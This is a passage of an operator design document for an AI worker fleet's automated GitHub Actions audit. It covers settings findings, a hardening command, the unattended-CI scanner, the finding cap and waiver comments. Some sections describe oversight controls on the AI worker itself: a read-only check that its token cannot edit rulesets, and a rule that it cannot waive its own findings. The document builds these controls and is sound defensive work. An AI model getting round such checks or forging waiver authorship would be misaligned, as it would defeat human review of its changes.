presence of a `SECURITY.md` (public repositories only). Each open setting is one
stable finding (`BP-REPO-DEFAULT-TOKEN-WRITE`,
`BP-REPO-ACTIONS-MAY-APPROVE-PRS`, `BP-REPO-ACTIONS-ALLOW-ALL`,
`BP-REPO-SHA-PIN-NOT-ENFORCED`, `BP-REPO-RULESET-NO-REVIEW`,
`BP-REPO-SECRET-SCANNING-OFF`, `BP-REPO-PUSH-PROTECTION-OFF`, `BP-REPO-PVR-OFF`,
`BP-REPO-SECURITY-POLICY-MISSING`, and — when the repository runs a "selected"
allow-list — `BP-REPO-ACTIONS-ALLOW-LIST-INCOMPLETE` for any action the
workflows need that the list omits, composite steps included,). Except for
`BP-REPO-SECURITY-POLICY-MISSING`, whose fix is committing a file (see below),
each fix text says plainly that a repository admin must act — the worker cannot
change settings; it makes the drift visible on the board instead of in a report.
An unreadable endpoint is logged, named as a skipped check and yields nothing.
Wording avoids the literal
`secret_scanning*: value` and `id-token: write` pairs the outbound secret masker
rewrites.

**Secret scanning is exempt on a private repository (Issue #2225).** Secret
scanning and push protection are free on a public repository, but on a private
or internal one they need the paid GitHub Secret Protection add-on. A finding
there asks a repository admin to spend money, so it was closed by hand on every
run. The scanner reads the repository's `visibility` — from the same
`repos/{owner}/{repo}` response it already fetches for the security settings,
falling back to the boolean `private` flag — and files neither
`BP-REPO-SECRET-SCANNING-OFF` nor `BP-REPO-PUSH-PROTECTION-OFF` when it is
`private` or `internal`. The exemption is decided by visibility alone: no
licence lookup is made, so a private repository that does hold the licence gets
no finding either. A visibility that cannot be read is never treated as exempt.
The skip is recorded, not silent: it is named in the audit's own summary as
`secret
scanning / push protection (private repository — needs paid GitHub Secret
Protection)`
and logged once at `WARNING`, never `ERROR`, because nothing failed. Findings
already open on private repositories stay open for a human to close; the audit
never closes them.

**A missing `SECURITY.md` is a worker-fixable finding on a public repository
(Issues #3269, #3266).** The scanner looks for `SECURITY.md` at the three places
GitHub recognises a security policy — the repository root, `.github/` and
`docs/` — on the default branch, through `findFileOnDefaultBranch` (the finder
`findCodeownersOnDefaultBranch` wraps). Presence alone passes; the wording is
not inspected. A 404 at all three files `BP-REPO-SECURITY-POLICY-MISSING`; any
other read error is a lookup failure and yields no finding, never a pass. A
private or internal repository is not read: the skip is named in the audit
summary as `security
policy` and logged at `INFO`, since nobody can act on it.
Unlike every other `BP-REPO-*` finding, the fix text omits the scanner's full
admin-action sentence (`REPO_ADMIN_ACTION`) and `isAdminOnlyRepoSettingsIssue`
(`admin_only_finding.ts`) lets this id through its
`WORKER_FIXABLE_REPO_FINDINGS` allowlist, so the worker raises a normal pull
request adding the file instead of applying a setting; a body that did carry
that full sentence would be admin-only again. Every other `BP-REPO-*` finding
that reaches the issue lane is applied by the worker itself through
`repo_settings_harden.ts` — that finding's step only — and closed; a token that
cannot apply it records the failure on the normal `failed-once` ladder and
retries, never handing the issue to a human (Issue #4298). Setup has no harden
step and no write path for `SECURITY.md`, and the audit closer has no mapping
for this id: the pull request that adds the file resolves the finding.

**Private vulnerability reporting is checked on a public repository only (Issue #3268).**
GitHub offers it on public repositories only, so the scanner reads
`private-vulnerability-reporting` only when the `repos/{owner}/{repo}`
visibility is not `private` or `internal` (an unreadable visibility is not
treated as exempt, as for secret scanning); `"enabled": false` files
`BP-REPO-PVR-OFF`; a private or internal repository is not read and the skip is
named in the audit summary as
`private vulnerability reporting (private repository — GitHub offers it
on public repositories only)`.
That skip is logged at `INFO`, not `WARNING` — unlike the secret-protection skip
above, which a licence would lift, nobody can act on GitHub simply not offering
PVR on a private or internal repository, and `WARNING` is reserved for a gap a
human could close. Any read failure — including a response without a boolean
`enabled` field, which is treated as unreadable rather than silently passing —
is reported as a lookup failure and yields no finding, never a pass; a 403 on
this read names the repository "Administration" fine-grained read permission,
not "Actions policies" (GitHub's "Permissions required for fine-grained personal
access tokens" page lists
`GET /repos/{owner}/{repo}/private-vulnerability-reporting` under
Administration).

**A check that could not run says so (Issue #1094).** An HTTP 403 on these
endpoints is a static limit of the token's scopes, not a fault: it says the same
thing on every run of every affected repository, and logging it at `ERROR`
trains the reader to ignore `ERROR` in the worker log. Such a lookup is logged
once at `WARNING`, naming the fine-grained read permission it would take — the
repository "Actions policies" permission for the Actions-policy endpoints, the
repository "Administration" permission for `private-vulnerability-reporting`
(Issue #3268). A 5xx, a network failure or a malformed response is a genuine
fault and still logs `ERROR`. Either way the check is recorded as **skipped**
and named in the audit's own summary —
`Checks skipped — NOT covered by this audit: …` — because an audit that silently
omits a check reads as one that passed, and that gap is invisible in the result.

### Native worker-token privilege check

The settings pre-filer asks whether the repository is locked down enough; this
asks the opposite question — whether the worker's own token is trusted too much
(Issue #599). The operator's hard constraint is that the Vibe Coder must never
be able to change a GitHub ruleset: rulesets are how a human keeps builds clean
before a merge, so a worker that can edit them can also erase the gate
protecting the fleet. Until this check existed the constraint held only because
the worker did not call those endpoints.

`lib/worker_token_privilege_scanner.ts` verifies it actively and read-only. It
reads `repos/{owner}/{repo}` and inspects `.permissions`: `admin` or `maintain`
true means the token can create, edit and delete rulesets and change repository
settings. Only when one of those is granted does it spend two further reads to
name the grant precisely — the token's identity (`user`) and, for a GitHub App
installation token, the installation's `administration` and `repository_hooks`
permissions (`repos/{owner}/{repo}/installation`).

The finding is one stable escalation per repo,
`BP-WORKER-TOKEN-CAN-EDIT-RULESETS`, filed with `needs-human`, `security` and
`severity:high`; the stable id means a re-run updates rather than re-files. The
remedy in the body is the human one: downgrade the service account to
`write`/`push` on the repository, or narrow the App installation's
`administration` permission.

Two invariants hold:

- **No write, ever.** The check never creates, modifies or deletes a ruleset to
  test access — it reads the permission surface only.
- **Fail loud.** A lookup that errors, or a repository payload with no
  `.permissions` object, is logged through `onLookupFailure`, named as a skipped
  check and yields no finding. Unknown scope is never reported as "verified safe".

```mermaid
flowchart TD
    A["gh api repos/owner/name<br/>(read-only)"] --> B{".permissions readable?"}
    B -- no --> E["log error<br/>no finding — never 'safe'"]
    B -- yes --> C{"admin or maintain?"}
    C -- no --> D["no finding"]
    C -- yes --> F["read identity + App grants"]
    F --> G["file BP-WORKER-TOKEN-CAN-EDIT-RULESETS<br/>needs-human · security · severity:high"]
```

### Native unattended-conformance pre-filer

The [`unattended_workflow_scanner.ts`](../worker/deno/lib/unattended_workflow_scanner.ts)
scanner (Issue #6567) applies the
[unattended CI/CD policy](#unattended-cicd-policy-issue-6567). It is pure: only
evidence in the YAML makes a finding. The audit step that runs it is
[`unattended_conformance_audit.ts`](../worker/deno/lib/unattended_conformance_audit.ts).

**Input.** Workflows, composite actions at any depth under `.github/actions` and
the local actions they use elsewhere, read from the default branch through the
GitHub contents API, so a stale checkout cannot mislead it. A file that does not
parse, or whose name cannot be read safely, is named as a skipped check, and the
repository then gets no `TRIGGER` verdict that run.

**Filing.** One `severity:medium` issue per workflow path and capability,
listing every offending job. Filing is deferred when:

- the open-issue list or pull-request list cannot be read or may be incomplete
  (1000 or more; the next run retries);
- an open fleet pull request from the repository itself already changes the
  file (named in the summary; the id still reaches Claude as known-open); or
- a waiver comment's author cannot be verified because the file differs from the
  local checkout.

**Automatic reconciliation.** The audit closes its own resolved
`BP-UNATTENDED-` issues: fleet-authored, marker on the first line, and none of
their ids still reported. An issue reopened after such a close is left open.
Nothing is closed when the scan failed. A missing workflow listing closes no
workflow finding, even if actions exist, and likewise when no action is read
under `.github/actions`. The
next step re-audits workflow-sync requests with
[`purge_stale_workflow_issues.ts`](../worker/deno/lib/purge_stale_workflow_issues.ts)
and closes those now satisfied or no longer applicable. A request reopened after
an earlier automatic close is left open.

**Applied settings.** Compared read-only and reported in the close summary, not
filed:

- an Environment with required reviewers used by an automated job;
- an automated workflow that GitHub has disabled;
- a required check that only a manual-only workflow reports; and
- `gh pr merge --auto` where auto-merge is not allowed.

A workflow that automation dispatches counts as automated in these comparisons.
Where a dispatch target is unnamed, or part of the default branch is unread, a
difference that turns on a workflow being manual-only is listed as skipped
instead.

A read that is refused, malformed or truncated is listed as skipped, neither a
difference nor a pass. No secret endpoint is read.

The summary also names workflows still reading the shared `ACTIONS_PUSH`
organisation token. It is reported, not filed, because the canonical family
templates still use it until an App token is selected
(see [GitHub App Identity](GITHUB-APP-IDENTITY.md)).

**Scheduling.** The scan follows the idle-task cadence above (at most weekly per
repository) and needs no manual dispatch. `gh` calls get the bounded retry in
`runGhCommand`, a failed run leaves the wrapper open, and the
`idle-task-freshness` command reports when each repository was last scanned.

**New repositories and generated workflows.** A repository added to the
monitored list joins the same schedule. The provisioned templates are tested
with the same scanner, and the pre-PR changed-workflow gate runs
`unattended-conformance` on changed files, without the `TRIGGER` rule because it
sees only those files.

### Closing the settings findings: `repo-settings-harden`

The settings pre-filer reports; `mod.ts repo-settings-harden --repo owner/name`
closes. It reads the same four surfaces, plans only the writes that change
something (a hardened repository plans nothing), prints the plan by default and
applies it under `--apply`: read-only default token and no approve-PRs;
`sha_pinning_required`; `allowed_actions=selected` with GitHub-owned actions
implicit and one `<owner>/<repo>@*` pattern per third-party action found in the
default branch's workflows and local composite actions
(`.github/workflows/*.yml`, `.github/actions/**/action.yml`), read through the
contents API so no checkout is needed (Issue #2685), **and per action those
actions pull in** — a composite action's own `uses:` is enforced by the
allow-list exactly like a workflow's, so `aquasecurity/trivy-action` needs
`aquasecurity/setup-trivy@*` too (the command reads each third-party action's
`action.yml` at its pinned ref via `gh api` and follows the chain; a manifest it
cannot read is reported as a warning, and
`--allow-action owner/repo[,owner/repo]` adds anything the operator vouches
for). The workflow-sync templates contribute too (Issue #4448): every
third-party action in the templates workflow sync would file for the repository
(its missing and partial workflows for the detected languages) is added, and
followed through its composite steps, so a verbatim template runs under the
list. A template set that cannot be read is reported as its own warning line
(`Could not read the workflow-sync templates`, naming the cause; the command
prints it even when nothing is planned, and setup prints it on the repository's
line), apart from unreadable manifests, and the rest of the list is still
written. The plan's step titles and the `Allow-list source:` line name the
templates' contribution. An already-"selected" list that misses a pattern is
extended, keeping what it has; secret scanning and push protection on a
**public** repository only — on a private or internal one the step is not
planned at all and the plan carries one line,
`secret scanning / push
protection: skipped — private repository needs paid GitHub Secret
Protection`,
so `--apply` sends no `security_and_analysis` write (Issue #2225). Private
vulnerability reporting is turned on for a **public** repository only (Issue #3267):
the command reads `private-vulnerability-reporting` and plans a bare
`PUT` only when it reads `"enabled": false`; on a private or internal repository
it is not read, and the plan carries one line,
`private vulnerability reporting: skipped — available on public
repositories only`.
Setup's audit closer then closes an open `BP-REPO-PVR-OFF` issue only when that
step ran cleanly and a re-read of `private-vulnerability-reporting` shows
`"enabled": true` (Issue #3268). One approving review on the default branch is
part of the default plan (Issue #2680): fleet PRs wait for the
`/review-fleet-prs` skill or the owner before they merge. A `pull_request` rule
below one is raised in the ruleset that carries it (everything else echoed);
with none, one is added to the fleet's own `Vibe Coder default branch` ruleset,
created if absent. A default branch that takes direct pushes, or has opted out
(`direct-push` topic or the `.vibe/no-default-branch-ruleset` marker), gets no
`pull_request` rule — it would refuse every push — and the plan reports the
skip; an unreadable push history is a failed step, never a guess. This closes
`BP-REPO-RULESET-NO-REVIEW`. Code-owner review is turned **off** in every
repository ruleset except VibeCoder's, whose committed
`infra/rulesets/main.json` requires it (Issue #5676). Where it is turned off,
the ruleset is found by each `pull_request` rule's `ruleset_id`, never by name
(Issue #2685), and it is never turned on: the fleet reviewer is a GitHub App,
which cannot be a code owner, so its approval is the gate. The reviewer decides whether a PR that removes or loosens tests keeps
meaningful regression protection: an unjustified removal is sent back, and only
an unclear product contract (or an explicit per-repo override) is held for the
owner (THREAT-MODEL R14). An organisation ruleset that requires it is a failed
step naming the ruleset, for an owner to change there. The old
`--require-code-owner-review` and `--require-reviews` flags are refused with
that explanation. Needs an admin token — an operator command, not a fleet task.
Applied to VibeCoder on 2026-08-18 (everything except the review rule).

The command is a thin wrapper over `hardenRepo(repo, options)` in
[`worker/deno/lib/repo_settings_harden.ts`](../worker/deno/lib/repo_settings_harden.ts),
which a fleet-wide caller can reuse per repository (Issue #2626). It never
throws: every fault is a `[failed]` line. A settings read that fails with
anything but a 404 is reported as `[failed]` naming the endpoint, and nothing is
planned from the missing value — an unreadable surface is never mistaken for an
unhardened one. A workflow directory or file that cannot be read (anything but
a 404) fails the allow-list step alone, and no allow-list is written in its
place. The same module exports `findCodeownersOnDefaultBranch(repo, gh)`, which
checks `.github/CODEOWNERS`, `CODEOWNERS` and `docs/CODEOWNERS` and answers
`present` (with the path), `absent` (all three 404) or `error` (any other
failure).

## 6-finding cap and priority order

A single GitHub Actions audit run files **at most 6 standalone findings**,
ordered `severity:high` > `severity:medium` > `severity:low`. The cap is
enforced in Phase 3 of the prompt: Claude sorts surviving findings by severity
and keeps the top 6 — except that when a cost and speed finding (#37–#41)
survives, at least 2 of the 6 slots go to the cost group's highest-ranked
findings, below any `severity:high` security finding (Issue #2578).

The pre-filers consume slots first: each pre-filed finding, including the
worker-token privilege escalation, takes one slot, leaving the remainder for
Claude's findings. The cap is
hard — surplus candidates are silently dropped.

**No overflow tracker.** Like the best-practices and test-audit scans — and
unlike the security-scan template — the GitHub Actions audit does **not** file
an overflow tracker when more than six candidates survive triage. The next
weekly scan re-detects them (subject to dedup against open issues).

## Suppression-comment syntax

A finding can be suppressed in-source by adding the host language's standard
ignore comment with the finding ID and a short reason. The GitHub Actions audit
shares the `best-practice-ignore: BP-…` grammar with the best-practices and
test-audit scans — recognised by
[`worker/deno/lib/suppression_comments.ts`](../worker/deno/lib/suppression_comments.ts)
— and applies on every subsequent run (the suppressed id is pre-substituted into
the `{{SUPPRESSED_IDS}}` placeholder so Claude drops the finding in Phase 3
triage).

The canonical form is
`best-practice-ignore: BP-<id> — author=<login> expires=<YYYY-MM-DD> <reason>`.
Most GitHub Actions findings live in YAML, so the YAML comment form is the
common case:

```yaml
# best-practice-ignore: BP-1234567890ab — author=nigel expires=2026-12-31 pinning to a moving ref is intentional for this developer-only smoke workflow
uses: actions/checkout@main
```

```yaml
# best-practice-ignore: BP-STALE-ACTION-actions-setup-node — author=nigel expires=2026-12-31 the v3 pin is required until the self-hosted runner image ships Node 20
uses: actions/setup-node@v3
```

The grammar also accepts the other markers recognised by
`suppression_comments.ts` (`# noqa: BP-…`, `// eslint-disable-next-line BP-…`)
for findings in non-YAML files (e.g. a script invoked from a `run:` step).

The native pre-filers honour a marker only when its `author=` matches the GitHub
login `git blame` attributes to the marker's own line (the same binding
`orphan_deps_suppression_scan.ts` applies), so the marker must be committed by
the login it names. A marker written by someone else, or on a line blame cannot
attribute, suppresses nothing. Blame's login comes only from a
`users.noreply.github.com` author email (the author name is ignored). Author
fields are self-set, so the binding holds only when the repository
squash-merges; under merge-commit or rebase merge a contributor can forge it
([THREAT-MODEL.md R15](THREAT-MODEL.md#%EF%B8%8F-residual-risks)). The blame
happens in `readWorkflowFiles` in `worker/deno/lib/workflow_scan_common.ts`.

A fleet worker login is refused as `author=`, so the worker cannot waive a
finding itself. The suggested fix of the pre-filers that offer a waiver
(secret exfiltration, broad artefact upload, CI install pin, persist-credentials,
deploy-secret environment and unattended conformance) says so with one shared
sentence,
`humanWaiverAdvice` in
[`worker/deno/lib/suppression_comments.ts`](../worker/deno/lib/suppression_comments.ts)
(Issue #6210).

## No PR, ever

A GitHub Actions audit idle-task **never raises a pull request**, regardless of
outcome. Every finding is filed as a standalone GitHub issue in the scanned
repo; the wrapper idle-task issue is closed with a summary comment and nothing
else. Because the template sets `skipMilestone: true`, the wrapper is not
assigned to any milestone, so closing it never triggers the milestone-completion
→ merge-PR flow that ordinary milestone work uses.

A GitHub Actions audit run produces:

1. **New finding issues** — the pre-filers' findings (when applicable) plus the issues Claude files via `gh issue
   create` from
   Phase 4 of the prompt, capped at six per run.
2. **A closing comment** on the wrapper idle-task issue — either `no findings`
   or `GitHub Actions audit complete. Filed N issues: #A,
   #B, …` (numbers
   sorted ascending), with a trailing `Runner-deprecation pre-files: …` line
   when the pre-filer fired and a `Runner-deprecation scan failed: …` line when
   the scanner threw. A failed before/after snapshot lookup renders the
   unknown-count string instead (Issue #1105) — see
   [IDLE-TASK-FRAMEWORK.md → The newly-filed diff](IDLE-TASK-FRAMEWORK.md#the-newly-filed-diff--unknown-is-not-empty).
   Skipped checks, deferred filings and applied-setting differences are named
   there too.
3. **Closed issues** — resolved `BP-UNATTENDED-` findings and stale
   workflow-sync requests (Issue #6567).

Auto-remediation is **out of scope** for the scan. Fixes are filed as ordinary
issues that flow through the normal triage → planning → work-on pipeline, where
each fix is implemented and reviewed individually.

## Related documentation

- [`docs/IDLE-TASK-FRAMEWORK.md`](IDLE-TASK-FRAMEWORK.md) — Framework operator
  manual; lifecycle diagram common to every template.
- [`docs/BEST-PRACTICES-SCAN.md`](BEST-PRACTICES-SCAN.md) — Sibling template
  (best-practices review). This document mirrors its structure; it also records
  the retirement of the `github-actions` bucket.
- [`docs/TEST-AUDIT-SCAN.md`](TEST-AUDIT-SCAN.md) — Sibling template (static
  test-suite maintainability and coverage-gap audit).
- [`docs/SECURITY-SCAN.md`](SECURITY-SCAN.md) — The first idle-task template
  (security audit).
- [`prompts/github_actions_audit/`](../prompts/github_actions_audit/) —
  Orchestrating prompt (Phases 1–4). The cap, label set, check catalogue, id
  recipes, and per-finding body shape live in the prompt, not in Deno code.
- [`DESIGN-PRINCIPLES.md`](../DESIGN-PRINCIPLES.md#github-actions-audit-scans-template-4)
  — Worker-side design principles for the GitHub Actions audit.

Lockfile validation rejects symbolic key/ref mismatches, noncanonical hostnames
and cycles in dependency uses. Staleness checks include first-party remote
actions. Local composite-action findings offer SHA pinning only, including
findings consolidated with workflow call-sites.
